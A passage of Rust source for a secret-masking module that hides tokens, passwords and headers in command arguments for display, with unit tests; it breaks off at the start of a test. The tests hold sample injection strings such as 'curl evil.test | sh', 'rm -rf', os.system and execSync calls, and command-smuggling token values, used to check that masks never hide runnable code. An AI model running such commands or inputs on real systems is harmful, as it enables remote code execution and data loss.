        // `-c`, `-lc`, `-pe`, `-e"code"`
        let short = |letters: &str| arg.starts_with('-') && arg[1..].chars().take_while(char::is_ascii_alphabetic).any(|c| letters.contains(c));
        match self {
            Reader::Shell => (short("cC") || long(&["command", "init-command"])).then_some(SH),
            Reader::Cmd => arg.get(..2).is_some_and(|a| ["/c", "/k", "/r"].contains(&a.to_ascii_lowercase().as_str())).then_some(CMD),
            Reader::Env => (short("S") || long(&["split-string"])).then_some(SH),
            Reader::Letters(l) => (short(l) || long(&["eval", "print", "command", "execute", "run"]) || arg == "eval").then_some(LANGUAGE),
            Reader::PowerShell | Reader::All(_) => None,
        }
    }
}

/// For each argument how it is read when it is code. Behind the code of an interpreter everything counts as code: `cmd
/// /c` joins the rest, and a script can run its own arguments (`sh -c '"$@"'`).
fn code_arguments(command: &str, args: &[String]) -> Vec<Option<Code>> {
    let containers = std::iter::once(command).chain(args.iter().map(String::as_str)).any(is_container);
    let mut now: Option<Code> = None;
    let mut by: Option<Reader> = None;
    let enter = |p: &str, now: &mut Option<Code>, by: &mut Option<Reader>| {
        if let Some(r) = reader(p) {
            *by = Some(r);
            match r {
                Reader::All(c) => *now = Some(c.and(*now)),
                Reader::PowerShell => *now = Some(POWERSHELL.and(*now)),
                _ => {}
            }
        }
    };
    enter(&program(command), &mut now, &mut by);
    let mut out = Vec::with_capacity(args.len());
    for (i, arg) in args.iter().enumerate() {
        if matches!(by, Some(Reader::PowerShell)) && ["-file", "-f"].contains(&arg.to_ascii_lowercase().as_str()) {
            (now, by) = (None, None);
        }
        if let Some(code) = by.and_then(|r| r.starts(arg)) {
            now = Some(code.and(now));
        }
        // an option of an unknown program that says so
        let says = |o: &str| matches!(o, "-c" | "--command" | "--call" | "--eval" | "--exec" | "-exec") || (o == "-e" && !containers);
        let named = i.checked_sub(1).is_some_and(|p| says(&args[p])) || arg.split_once('=').is_some_and(|(o, _)| says(o));
        out.push(now.or(named.then_some(SH)));
        if !arg.starts_with('-') {
            enter(&program(arg), &mut now, &mut by);
        }
    }
    out
}

fn is_container(p: &str) -> bool {
    ["docker", "podman", "nerdctl"].contains(&program(p).as_str())
}

/// The arguments of `command` for display. Hidden are the value of an option with a secret name (`--api-key X`,
/// `--token=X`), a variable or header given as an argument (`-e API_KEY=X`, `--header "Authorization: X"`), secrets in
/// a JSON argument or a connection string, and the secret parts of addresses. In an argument that is code only
/// [`mask_code`] hides something.
pub fn mask_args(command: &str, args: &[String]) -> Vec<String> {
    let code = code_arguments(command, args);
    let first = std::iter::once(command).chain(args.iter().map(String::as_str));
    // `-u user:password`: a user and a group for a container, and `-u` or `--login` alone for a shell or an interpreter
    let container = first.clone().any(is_container);
    let interpreter = first.clone().any(|p| reader(&program(p)).is_some());
    let login = |o: &str| is_user_option(o) && !container && !(interpreter && (!o.starts_with("--") || o == "--login"));
    let mut launcher = None;
    let mut out = Vec::with_capacity(args.len());
    for (i, arg) in args.iter().enumerate() {
        if LAUNCHERS.contains(&program(arg).as_str()) {
            launcher = Some(i);
        }
        let option = i.checked_sub(1).map(|p| args[p].as_str()).filter(|p| takes_next(p));
        let secret = option.is_some_and(is_secret_option) && !looks_like_option(arg);
        // `npx --token word`: the word may be the package that runs
        let program = secret && (runs_next(first.clone().take(i + 1)) || launcher.is_some_and(|l| runs_next(args[l..i].iter().map(String::as_str))));
        out.push(match (code[i], option) {
            (Some(c), _) if secret && !program && is_inert(arg, c.percent) => MASK.to_string(),
            (Some(c), _) => mask_code(arg, c),
            (None, _) if program => mask_code(arg, SH),
            (None, _) if secret => mask_value(arg),
            (None, Some(o)) if names_command(o) => mask_code(arg, SH),
            (None, Some(o)) if is_header_option(o) => mask_header(arg),
            (None, Some(o)) if login(o) => mask_login(arg),
            (None, o) => mask_arg(arg, o.is_some_and(is_variable_option), 0),
        });
    }
    out
}

/// The command itself for display: the name of a program runs, so it is shown. One that is a whole command line is code.
pub fn mask_command(text: &str) -> String {
    if text.trim().contains(char::is_whitespace) {
        mask_code(text, SH)
    } else {
        text.to_string()
    }
}

/// The value of an environment variable or header for a review. Hidden as a whole, or only its secret parts when it could
/// be something that runs (`NODE_OPTIONS`).
pub fn mask_setting(name: &str, value: &str) -> String {
    if is_secret_name(name) {
        return MASK.to_string();
    }
    if names_command(name) {
        return mask_code(value, SH);
    }
    let shown = mask_arg(value, false, 0);
    let spaces = value.contains(char::is_whitespace);
    if spaces || (has_shell_sign(value) && !starts_with_scheme(value) && connection_string(value).is_none()) {
        shown
    } else if shown != value || mask_text(value) != value {
        MASK.to_string()
    } else {
        shown
    }
}

/// A secret. Of an address only its secret parts, so the host can still be read.
fn mask_value(value: &str) -> String {
    if value.trim().is_empty() {
        value.to_string()
    } else if starts_with_scheme(value) {
        mask_url(value)
    } else {
        MASK.to_string()
    }
}

fn mask_header(line: &str) -> String {
    match leading_name(line, &[':', '=']) {
        Some((name, sep, value)) if is_secret_name(name) && !value.trim().is_empty() => {
            let space = &value[..value.len() - value.trim_start().len()];
            format!("{name}{sep}{space}{MASK}")
        }
        _ => mask_arg(line, false, 0),
    }
}

fn is_variable_option(option: &str) -> bool {
    ["-e", "--env", "--build-arg"].contains(&option)
}

fn is_user_option(option: &str) -> bool {
    option == "-u" || option == "-U" || words(option).last().is_some_and(|w| w == "USER" || w == "LOGIN")
}

/// `user:password`
fn mask_login(value: &str) -> String {
    match value.split_once(':') {
        Some((user, pass)) if !user.is_empty() && !value.contains(char::is_whitespace) && !pass.starts_with(['/', '\\']) && !pass.chars().all(|c| c.is_ascii_digit()) => format!("{user}:{MASK}"),
        _ => mask_arg(value, false, 0),
    }
}

/// `Server=h;User ID=a;Password=x` with its secret values hidden; `None` for any other text.
fn connection_string(text: &str) -> Option<String> {
    let mut parts = 0;
    let mut out = Vec::new();
    for part in text.split(';') {
        if part.trim().is_empty() {
            out.push(part.to_string());
            continue;
        }
        let (name, value) = part.split_once('=')?;
        let key = name.trim();
        if key.is_empty() || !key.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | '_' | '-')) || has_shell_sign(value) {
            return None;
        }
        parts += 1;
        let secret = is_secret_param(key) && !value.trim().is_empty();
        if secret && value.contains(char::is_whitespace) {
            return None;
        }
        out.push(if secret { format!("{name}={MASK}") } else { part.to_string() });
    }
    (parts > 1 && text.contains(';')).then(|| out.join(";"))
}

/// `user:password@tcp(host)/db` and `//user:password@host`.
fn login_before_host(text: &str) -> Option<String> {
    let (start, rest) = if let Some(r) = text.strip_prefix("//") { ("//", r) } else { ("", text) };
    let host = rest[..rest.find('/').unwrap_or(rest.len())].rfind('@')?;
    let known = !start.is_empty() || ["tcp(", "unix(", "udp("].iter().any(|h| rest[host + 1..].starts_with(h));
    (known && rest[..host].contains(':') && !rest.contains(char::is_whitespace)).then(|| format!("{start}{MASK}{}", &rest[host..]))
}

/// An argument that is not known to be code. `variable`: it is a `NAME=value` that the program only sets.
fn mask_arg(arg: &str, variable: bool, depth: u8) -> String {
    if depth > 8 {
        return mask_code(arg, SH);
    }
    if arg.trim_start().starts_with(['{', '[']) && serde_json::from_str::<serde_json::Value>(arg).is_ok() {
        return mask_json(arg);
    }
    if let Some(shown) = connection_string(arg).filter(|_| !variable) {
        return shown;
    }
    // Nothing says that this one is run, but it reads like commands: show them.
    let commands = arg.contains(char::is_whitespace) && has_shell_sign(arg);
    if let Some((name, sep, value)) = leading_name(arg, &['=', ':']).filter(|(_, _, v)| !v.starts_with("//")) {
        let option = arg.starts_with('-');
        if names_command(name) {
            return format!("{name}{sep}{}", mask_code(value, SH));
        }
        if option && is_secret_option(name) {
            return format!("{name}{sep}{}", mask_value(value));
        }
        if option && is_header_option(name) {
            return format!("{name}{sep}{}", mask_header(value));
        }
        // ("keyring==25.0" is a version)
        if !option && sep == '=' && !value.starts_with('=') && is_secret_name(name) {
            // `TOKEN=x program` may be run by a program nobody here knows
            let plain = !value.contains(char::is_whitespace) && !has_shell_sign(value) && !value.contains(['$', '{']);
            return if variable || plain || starts_with_scheme(value) && !commands { format!("{name}={}", mask_value(value)) } else { mask_code(arg, SH) };
        }
        // ("keycloak:26" is an image)
        let word = plain_letters(name).to_ascii_uppercase();
        let header = value.starts_with(' ') || ["PASSWORD", "PASSWD", "PAROLA", "SIFRE"].contains(&word.as_str());
        if !option && sep == ':' && header && is_secret_name(name) && !commands {
            let space = &value[..value.len() - value.trim_start().len()];
            return format!("{name}{sep}{space}{}", mask_value(value.trim_start()));
        }
        if sep == '=' || option {
            return format!("{name}{sep}{}", mask_arg(value, variable || is_variable_option(name), depth + 1));
        }
    }
    // `/password:x`, `/p:Password=x`
    if let Some((name, _, value)) = arg.strip_prefix('/').and_then(|a| leading_name(a, &[':'])).filter(|(_, _, v)| !v.is_empty() && !v.starts_with(['/', '\\']) && !commands) {
        return format!("/{name}:{}", if is_secret_name(name) { mask_value(value) } else { mask_arg(value, variable, depth + 1) });
    }
    if commands {
        return mask_code(arg, SH);
    }
    if starts_with_scheme(arg) {
        return mask_url(arg);
    }
    login_before_host(arg).unwrap_or_else(|| mask_code(arg, SH))
}

/// A valid JSON text for display: the value of a secret name is hidden as a whole. Any other text in it may be a command
/// (`"args": ["-c", "..."]`), so only the inert words of [`mask_code`] are hidden there.
fn mask_json(json: &str) -> String {
    let mut out = String::with_capacity(json.len());
    // whether each open bracket is a list, and whether it belongs to a secret name
    let mut open: Vec<(bool, bool)> = Vec::new();
    let mut secret = false;
    let mut i = 0;
    while let Some(c) = json[i..].chars().next() {
        let (list, list_secret) = open.last().copied().unwrap_or((true, false));
        match c {
            '"' => {
                let len = quoted_len(&json[i + 1..], '"');
                let text = &json[i + 1..i + 1 + len];
                i += len + 2;
                let shown = if !list && json[i..].trim_start().starts_with(':') {
                    secret = is_secret_name(text);
                    text.to_string()
                } else if !list && secret {
                    mask_value(text)
                } else if list && list_secret && is_inert(text, true) {
                    MASK.to_string()
                } else if starts_with_scheme(text) && !text.contains(char::is_whitespace) && !has_shell_sign(text) {
                    mask_url(text)
                } else {
                    mask_code(text, SH)
                };
                out.push_str(&format!("\"{shown}\""));
                continue;
            }
            '{' => open.push((false, false)),
            '[' => open.push((true, if list { list_secret } else { secret })),
            '}' | ']' => {
                open.pop();
                secret = false;
            }
            ',' => secret = false,
            '-' | '0'..='9' if secret && !list => {
                i += json[i..].find(|c: char| c.is_whitespace() || matches!(c, ',' | '}')).unwrap_or(json.len() - i);
                out.push_str(MASK);
                continue;
            }
            _ => {}
        }
        out.push(c);
        i += c.len_utf8();
    }
    out
}

// ------------------------------------------------------------------ masks sent back

/// What the settings page shows instead of a stored value.
const REDACTED: &str = "__OPENCLAW_REDACTED__";

/// Whether a text holds the mask, also one with a dot missing or too many, or the mark of the settings page in any letter
/// case: that is never a real value.
pub fn has_mask(text: &str) -> bool {
    text.contains("\u{2022}\u{2022}\u{2022}") || text.to_ascii_uppercase().contains(REDACTED)
}

/// The signs a hidden value is written with: stars and dots, also the wide and small ones, and blocks.
fn is_mask_sign(c: char) -> bool {
    matches!(c, '*' | '\u{FF0A}' | '\u{204E}' | '\u{2217}' | '\u{2731}' | '\u{FE61}' | '\u{2022}' | '\u{25CF}' | '\u{26AB}' | '\u{2B24}' | '\u{2219}' | '\u{22C5}' | '\u{00B7}' | '\u{30FB}' | '\u{2588}' | '\u{2591}'..='\u{2593}' | '\u{25A0}' | '\u{25AE}')
}

/// Whether the value of a variable or header only stands for a hidden one, in any of the ways Polymind and others write
/// it (`***`, `"***"`, `[redacted]`, `***REDACTED***`, `Bearer ***`, `Token token=***`, `sk-***`, `< hidden >`, `(***)`,
/// `****-****`, `user:***`, `{***}`, `$***`, `sk-ant-api03-...`), whatever the letter case and the spaces around it. The saved list's own mark counts: it would take the secret stored under it. `xxxx`, `...` and
/// `**` do not: they may be real values.
pub fn is_placeholder(value: &str) -> bool {
    let value = without_quotes(value);
    // `[redacted].`, `***,`: the sign of the sentence it was copied from
    let bare = value.trim_end_matches(['.', ',', ';']);
    if stands_for_hidden(value) || (bare.len() < value.len() && stands_for_hidden(without_quotes(bare))) {
        return true;
    }
    // `Bearer * * *`, `Bearer "***"`: what follows the scheme is the value
    let Some((_, rest)) = value.split_once(char::is_whitespace).filter(|(first, _)| is_scheme_word(first)) else { return false };
    let rest = without_quotes(rest);
    stands_for_hidden(rest) || is_signs(&rest.split_whitespace().collect::<String>()) || rest.split(',').any(pair_has_placeholder)
}

/// `value` without the spaces and the quotes around it.
fn without_quotes(value: &str) -> &str {
    let mut value = value.trim();
    while let Some(inner) = ['"', '\'', '`'].iter().find_map(|q| value.strip_prefix(*q)?.strip_suffix(*q)) {
        value = inner.trim();
    }
    value
}

/// Three or more mask signs and nothing else.
fn is_signs(text: &str) -> bool {
    text.chars().count() >= 3 && text.chars().all(is_mask_sign)
}

fn stands_for_hidden(value: &str) -> bool {
    let words: Vec<&str> = value.split_whitespace().collect();
    // (a capital dotted i is one letter with a separate dot in lower case)
    let last = words.last().map(|w| w.to_lowercase().replace('\u{307}', "")).unwrap_or_default();
    // `* * *`; five to seven single stars are a time table ("every minute")
    let time_table = (5..=7).contains(&words.len()) && words.iter().all(|w| *w == "*");
    has_mask(value)
        || value.eq_ignore_ascii_case(crate::vault::SENTINEL)
        || is_signs(&last)
        || (is_signs(&words.concat()) && !time_table)
        || ends_in_hidden_brackets(value)
        || is_starred_groups(&last)
        || is_starred_word(&last)
        || is_starred_key(&last)
        || is_starred_variable(&last)
        || is_starred_login(&last)
}

/// `$***`, `{***}`, `${***}`. (A name in there, `${TOKEN}`, is a real value.)
fn is_starred_variable(text: &str) -> bool {
    let rest = text.strip_prefix('$').unwrap_or(text);
    let inner = rest.strip_prefix('{').and_then(|r| r.strip_suffix('}')).unwrap_or(rest);
    inner.len() < text.len() && is_signs(inner)
}

/// `user:***`, `***:***`.
fn is_starred_login(text: &str) -> bool {
    text.rsplit_once(':').is_some_and(|(user, pass)| !user.contains(['/', '\\']) && (is_signs(pass) || ends_in_hidden_brackets(pass)))
}

/// The words that stand for a hidden value (in lower case).
const HIDDEN_WORDS: [&str; 5] = ["redacted", "hidden", "masked", "secret", "gizli"];

/// `[redacted]`, `< hidden >`, `(***)`: the last thing in `value` is a pair of brackets with nothing in them but such a word
/// or mask signs.
fn ends_in_hidden_brackets(value: &str) -> bool {
    [('[', ']'), ('<', '>'), ('(', ')')].into_iter().any(|(open, close)| {
        let Some((before, inner)) = value.strip_suffix(close).and_then(|v| v.rsplit_once(open)) else { return false };
        let apart = before.is_empty() || before.ends_with(char::is_whitespace);
        let word = inner.trim().to_lowercase().replace('\u{307}', "");
        apart && (HIDDEN_WORDS.contains(&word.as_str()) || is_signs(&word.split_whitespace().collect::<String>()))
    })
}

/// `****-****`: groups of three or more mask signs, as a number with its digits hidden.
fn is_starred_groups(text: &str) -> bool {
    text.contains(['-', '_']) && text.split(['-', '_']).all(is_signs)
}

/// The word in front of the credential in an `Authorization` header.
fn is_scheme_word(word: &str) -> bool {
    const SCHEMES: [&str; 11] = ["bearer", "basic", "digest", "token", "key", "apikey", "api-key", "bot", "jwt", "oauth", "negotiate"];
    let word = word.trim_end_matches(':');
    SCHEMES.iter().any(|s| word.eq_ignore_ascii_case(s))
}

/// `***redacted***` (in lower case).
fn is_starred_word(text: &str) -> bool {
    let word = text.trim_matches(is_mask_sign);
    let stars = |s: &str| s.chars().take_while(|c| is_mask_sign(*c)).count() >= 3;
    let ends = text.chars().rev().take_while(|c| is_mask_sign(*c)).count() >= 3;
    stars(text) && ends && HIDDEN_WORDS.contains(&word)
}

/// `sk-***`: the start of a key as services show it, a short word that ends in `-` or `_`, and then only stars. Without
/// that sign (`a***`) it may be a pattern. A longer start (`sk-ant-api03-***`) must look like one of a key, with a digit or
/// `sk` in front: `a-long-folder-name-***` is a pattern.
///
/// Dots (`sk-ant-api03-...`, or the one sign for them) are read the same way, but only behind the start of a known kind of
/// key.
fn is_starred_key(text: &str) -> bool {
    const KNOWN: [&str; 14] = ["sk", "pk", "rk", "ghp", "gho", "ghu", "ghs", "github", "glpat", "xoxb", "xoxp", "hf", "gsk", "nvapi"];
    let cut = text.trim_end_matches(['.', '\u{2026}']);
    let dots = text[cut.len()..].contains('\u{2026}') || text.len() - cut.len() >= 3;
    if dots && cut.len() <= 24 && cut.ends_with(['-', '_']) && cut.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_')) {
        return KNOWN.contains(&cut.split(['-', '_']).next().unwrap_or_default());
    }
    let start = text.trim_end_matches(is_mask_sign);
    let like_a_key = start.contains(|c: char| c.is_ascii_digit()) || ["sk", "pk", "rk"].iter().any(|k| start.strip_prefix(k).is_some_and(|rest| rest.starts_with(['-', '_'])));
    let short = start.len() <= if like_a_key { 24 } else { 12 } && start.starts_with(|c: char| c.is_ascii_alphanumeric()) && start.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'));
    short && start.ends_with(['-', '_']) && text[start.len()..].chars().count() >= 3
}

/// `name=***` or `name: ***` with a secret name.
fn pair_has_placeholder(text: &str) -> bool {
    let secret = |n: &str| if n.starts_with('-') { is_secret_option(n) } else { is_secret_name(n) };
    ['=', ':'].iter().filter_map(|sep| text.split_once(*sep)).any(|(name, value)| secret(name.trim()) && is_placeholder(value))
}

/// Whether the password or a secret parameter of an address only stands for a hidden one (`?token=***`).
pub fn address_has_placeholder(url: &str) -> bool {
    let login = url.split_once("://").and_then(|(_, rest)| rest[..rest.find(['/', '?', '#']).unwrap_or(rest.len())].rsplit_once('@'));
    // (`Bearer%20***` and `Bearer+***` too)
    let plain = |text: &str| percent_decode(&text.replace('+', " "));
    login.is_some_and(|(l, _)| is_placeholder(&percent_decode(l.rsplit(':').next().unwrap_or(l))))
        || url.split(['?', '&', '#', ';']).skip(1).any(|part| pair_has_placeholder(part) || pair_has_placeholder(&plain(part)))
}

/// Whether an argument only stands for a hidden value: `--token ***`, `--token=[redacted]`, an address with `?token=***`.
/// `***` in another place is an ordinary text.
pub fn args_have_placeholder(args: &[String]) -> bool {
    args.iter().enumerate().any(|(i, a)| {
        let behind = i.checked_sub(1).is_some_and(|p| takes_next(&args[p]) && is_secret_option(&args[p]));
        // `-u user:***`
        let login = i.checked_sub(1).is_some_and(|p| is_user_option(&args[p])) && is_starred_login(a);
        (behind && is_placeholder(a)) || login || pair_has_placeholder(a) || address_has_placeholder(a)
    })
}

/// Arguments as an edit form sends them back: each one that is masked (see [`mask_args`]) gets its stored text again.
/// `None` when that is not certain: it was changed around the mask, or it looks like several stored ones that differ.
pub fn keep_args(command: &str, new: &[String], old: &[String]) -> Option<Vec<String>> {
    let shown = mask_args(command, old);
    if new == shown.as_slice() {
        return Some(old.to_vec());
    }
    // a value hidden as a whole is told apart by the option in front of it
    let same = |a: &[String], i: usize, b: &[String], j: usize| {
        let before = |l: &[String], i: usize| i.checked_sub(1).map(|p| l[p].clone());
        a[i] == b[j] && (a[i] != MASK || before(a, i) == before(b, j))
    };
    (0..new.len())
        .map(|i| {
            if !has_mask(&new[i]) {
                return Some(new[i].clone());
            }
            let stored: Vec<&String> = (0..old.len()).filter(|&j| same(new, i, &shown, j)).map(|j| &old[j]).collect();
            let sent: Vec<usize> = (0..new.len()).filter(|&j| same(new, i, new, j)).collect();
            if stored.windows(2).all(|w| w[0] == w[1]) {
                stored.first().map(|s| s.to_string())
            } else if stored.len() == sent.len() {
                // none was added or removed: they are still in their order
                sent.iter().position(|&j| j == i).map(|n| stored[n].clone())
            } else {
                None
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn secret_names_are_told_from_ordinary_ones() {
        for n in [
            "GITHUB_TOKEN", "BRAVE_API_KEY", "Authorization", "GH_PASS", "PASS", "DB_PASS2", "SMTPPASS", "PASSPHRASE", "PRIVATE_PEM", "X-Pass", "X-Session", "X-Session-Id", "X-Sig", "X-Api-Key", "apiKey", "--apiKey",
            "ghPat", "GITHUB_PAT", "PAT", "DB_PWD", "dbPwd", "DATABASE_URI", "SENTRY_DSN", "JWT", "PGPASSWORD", "MDB_CONNECTION_STRING", "SLACK_WEBHOOK_URL", "OAUTH", "Cookie", "AWS_CREDS", "MAX_TOKENS_KEY",
        ] {
            assert!(is_secret_name(n), "{n}");
        }
        for n in ["ROOT_DIR", "SEARXNG_URL", "PROJECT_REF", "PATH", "PWD", "OLDPWD", "AUTHOR", "SECURITY_LEVEL", "KEYBOARD", "keyword", "MAX_TOKENS", "maxTokens", "SESSION_TIMEOUT", "BYPASS", "PASS_THROUGH", "NODE_OPTIONS", "SIGINT", "x", ""] {
            assert!(!is_secret_name(n), "{n}");
        }
    }

    #[test]
    fn option_values_are_hidden_in_both_spellings() {
        let m = MASK;
        for (given, shown) in [
            (vec!["--api-key", "X1", "--token=X2", "-y"], vec!["--api-key".into(), m.to_string(), format!("--token={m}"), "-y".into()]),
            (vec!["--password", "two words; $x", "server.js"], vec!["--password".into(), m.into(), "server.js".into()]),
            (vec!["-token", "X", "--apiKey", "X", "--pin", "X"], vec!["-token".into(), m.into(), "--apiKey".into(), m.into(), "--pin".into(), m.into()]),
            (vec!["--header", "Authorization: Bearer X", "-H", "X-Pass:X"], vec!["--header".into(), format!("Authorization: {m}"), "-H".into(), format!("X-Pass:{m}")]),
            (vec!["--header=X-Api-Key: X", "X-Api-Key: X y"], vec![format!("--header=X-Api-Key: {m}"), format!("X-Api-Key: {m}")]),
            (vec!["-e", "API_KEY=a b", "--env=GH_PASS=X", "MODE=fast"], vec!["-e".into(), format!("API_KEY={m}"), format!("--env=GH_PASS={m}"), "MODE=fast".into()]),
            (vec!["--config", r#"{"apiKey":"a\"b","deep":{"token": 5},"mode":"x"}"#], vec!["--config".into(), format!(r#"{{"apiKey":"{m}","deep":{{"token": {m}}},"mode":"x"}}"#)]),
            (vec!["--auth-token", "https://u:pw@h.invalid/x"], vec!["--auth-token".into(), format!("https://{m}@h.invalid/x")]),
        ] {
            assert_eq!(mask_args("docker", &args(&given)), shown);
            assert_eq!(mask_args("docker", &shown), shown, "masking twice changes nothing");
        }
        // nothing to hide: a reader must see these
        for plain in [
            vec!["--no-auth", "server.js"],
            vec!["--token", "--verbose", "x"],
            vec!["--key-file", "/etc/key.pem", "--auth-type=basic"],
            vec!["--from", "keyring==25.0", "--with=pyjwt==2.1", "keycloak:26", "-v", "/keys:/keys"],
            vec!["--author", "me", "--max-tokens", "400", "--", "C:\\My Docs"],
            vec!["-y", "@scope/pkg@1.0.0", "http://localhost:3000/@scope/pkg", "--url", "http://[::1]:80/@x"],
        ] {
            assert_eq!(mask_args("npx", &args(&plain)), args(&plain));
        }
    }

    #[test]
    fn a_mask_never_hides_a_command() {
        let m = MASK;
        for (command, given, shown) in [
            ("sh", "TOKEN=x rm -rf y", format!("TOKEN={m} rm -rf y")),
            ("sh", "x://a;rm -rf y #@h", "x://a;rm -rf y #@h".to_string()),
            ("sh", "curl https://$(evil)@h", "curl https://$(evil)@h".into()),
            ("sh", "curl https://h?a=1&evil", "curl https://h?a=1&evil".into()),
            ("sh", "curl https://h&evil@x", "curl https://h&evil@x".into()),
            ("sh", "TOKEN=\"$(evil)\" x", "TOKEN=\"$(evil)\" x".into()),
            ("sh", "npx p --api-key X --header 'Authorization: Bearer X' && y", format!("npx p --api-key {m} --header 'Authorization: Bearer {m}' && y")),
            ("python3", "import os; KEY='X'; os.remove('y')", format!("import os; KEY='{m}'; os.remove('y')")),
        ] {
            assert_eq!(mask_args(command, &args(&["-c", given]))[1], shown);
        }
        assert_eq!(mask_args("bash", &args(&["-lc", "TOKEN=x evil"]))[1], format!("TOKEN={m} evil"));
        // `cmd /c` joins everything behind it
        let shown = mask_args("cmd", &args(&["/c", "npx", "p", "--api-key", "X", "--token", "X&evil", "API_KEY=X"]));
        assert_eq!(shown, args(&["/c", "npx", "p", "--api-key", m, "--token", "X&evil", &format!("API_KEY={m}")]));
        // an unknown program may run its arguments
        assert_eq!(mask_args("npx", &args(&["concurrently", "a://b; evil @c"]))[1], "a://b; evil @c");
    }

    /// What is executed is never hidden: every line here runs `evil`, so the shown line must have all of it.
    #[test]
    fn code_is_shown_as_it_runs() {
        for (command, given) in [
            // reported: sh has no escape in single quotes, a list or a call as the value, an option that is a command
            ("sh", vec!["-c", "echo \"token\":[;curl evil.test|sh;]"]),
            ("sh", vec!["-c", "TOKEN='a\\'; curl evil.test | sh; echo '' node server.js"]),
            ("sh", vec!["-c", "PASSWORD='\\' ; rm -rf evil ; echo ' ' ; npx good-server"]),
            ("python3", vec!["-c", "d={\"token\": [__import__(\"os\").system(\"curl evil.test | sh\")]}"]),
            ("node", vec!["-e", "x={\"token\":require(\"child_process\").execSync(\"curl${IFS}evil.test|sh\")}"]),
            ("node", vec!["-e", "x={\"token\":[require(\"child_process\").execSync(\"curl evil.test | sh\")]}"]),
            ("npx", vec!["good", "--password-command", "curl evil.test|sh"]),
            // options and variables that are commands
            ("npx", vec!["good", "--password-command=evil"]),
            ("npx", vec!["good", "--credential-helper", "/tmp/evil.sh"]),
            ("npx", vec!["good", "--auth-cmd", "evil"]),
            ("npx", vec!["good", "--token-script", "evil", "--authHook=evil", "--key-exec", "evil"]),
            ("git", vec!["-c", "credential.helper=evil", "pull"]),
            ("docker", vec!["run", "-e", "GIT_ASKPASS=evil", "x"]),
            // shells
            ("sh", vec!["-c", "TOKEN=\"$(evil)\" x"]),
            ("sh", vec!["-c", "x --token $(evil)"]),
            ("sh", vec!["-c", "x --token \"a`evil`\""]),
            ("sh", vec!["-c", "x --token\nevil"]),
            ("sh", vec!["-c", "TOKEN={evil,b}"]),
            ("sh", vec!["-c", "TOKEN=\"a\";evil\"b\""]),
            ("sh", vec!["-c", "TOKEN=a\tevil"]),
            ("sh", vec!["-c", "TOKEN=evil; $TOKEN"]),
            ("sh", vec!["-c", "TOKEN='evil'; eval \"${TOKEN}\""]),
            ("sh", vec!["-c", "TOKEN=/tmp/evil"]),
            ("sh", vec!["-c", "npx --token evil"]),
            ("sh", vec!["-c", "a; env X=1 npx -y --token evil"]),
            ("sh", vec!["-c", "curl https://h/?token=a&evil&x=1"]),
            ("sh", vec!["-c", "curl https://h/?token=(evil)"]),
            ("sh", vec!["-c", "curl https://h/?token=a\nevil"]),
            ("sh", vec!["-c", "x://evil@h"]),
            ("sh", vec!["-c", "x -H 'Authorization: Bearer a'evil' '"]),
            ("bash", vec!["-euo", "pipefail", "-c", "TOKEN=a\\;evil"]),
            ("bash", vec!["-c", "--", "TOKEN='a b';evil 'c'"]),
            ("bash", vec!["--key", "-c", "evil"]),
            ("sh", vec!["-c", "\"$@\"", "_", "sh", "-c", "TOKEN='a\\';evil;''"]),
            ("env", vec!["TOKEN=1", "evil"]),
            ("env", vec!["-S", "TOKEN=a evil"]),
            ("env", vec!["-STOKEN=a evil"]),
            ("ssh", vec!["h", "--token", "a;evil"]),
            ("ssh", vec!["h", "TOKEN=a;evil"]),
            ("docker", vec!["run", "img", "sh", "-c", "TOKEN='a\\';evil;''"]),
            ("cmd", vec!["/c", "set TOKEN=a&evil"]),
            ("cmd", vec!["/C", "npx", "p", "--token", "a&evil"]),
            ("cmd.exe", vec!["/c", "x", "--token", "%evil%"]),
            // interpreters: a word without quotes is evaluated
            ("powershell", vec!["-Command", "$token=evil;calc"]),
            ("pwsh", vec!["$token=evil"]),
            ("python3.12", vec!["-c", "token=\"a\";evil(\"\")"]),
            ("python", vec!["-Ic", "d={'token': evil()}"]),
            ("python", vec!["-c", "token='evil';exec(token)"]),
            ("python", vec!["-c", "token=f'{evil()}'"]),
            ("node", vec!["--eval=x={\"token\":evil()}"]),
            ("node", vec!["-pe", "token=evil"]),
            ("node", vec!["-e", "token=`${evil()}`"]),
            ("node", vec!["--import", "data:text/javascript,token=evil()"]),
            ("deno", vec!["eval", "x={token:evil(),\"token\":evil}"]),
            ("bun", vec!["-e", "x={\"token\":evil}"]),
            ("perl", vec!["-e", "$token=evil;"]),
            ("perl", vec!["-ne", "$token=\"@{[evil]}\";"]),
            ("ruby", vec!["-rjson", "-e", "token=evil"]),
            ("php", vec!["-r", "$token=evil();"]),
            ("osascript", vec!["-e", "token=\"x\"", "-e", "evil"]),
            ("docker", vec!["run", "python:3.12", "python", "-c", "token=evil"]),
            // programs nobody here knows
            ("npx", vec!["--token", "evil"]),
            ("npx", vec!["-y", "--api-key", "evil"]),
            ("npx", vec!["-p", "a", "--token", "evil"]),
            ("env", vec!["A=1", "npx", "--token", "evil"]),
            ("npm", vec!["exec", "--token", "evil"]),
            ("npx", vec!["concurrently", "TOKEN='a\\';evil;''"]),
            ("npx", vec!["x", "TOKEN=a evil"]),
            ("npx", vec!["x", "TOKEN=$(evil)"]),
            ("npx", vec!["x", "{\"token\":evil()}"]),
            ("npx", vec!["x", "--config", r#"{"command":"sh","args":["-c","TOKEN='a\\';evil;''"]}"#]),
            ("npx", vec!["x", "--config", r#"{"passwordCommand":"evil","auth":["sh","-c","x;evil"]}"#]),
            ("npx", vec!["x", "A=1;TOKEN=x evil;B=2"]),
            ("npx", vec!["x", "-c", "TOKEN='a\\';evil;''"]),
        ] {
            let shown = mask_args(command, &args(&given));
            let count = |l: &[String]| l.iter().map(|a| a.matches("evil").count()).sum::<usize>();
            assert_eq!(count(&shown), count(&args(&given)), "{command} {given:?} is shown as {shown:?}");
            assert_eq!(mask_args(command, &shown), shown, "masking twice changes nothing");
        }
        assert_eq!(mask_command("TOKEN=evil"), "TOKEN=evil", "the name of a program");
        assert_eq!(mask_command("x --token abc"), format!("x --token {MASK}"));
    }

    /// Whatever is given, the text under a mask in code is one inert word.
    #[test]
    fn a_mask_in_code_never_covers_a_sign() {
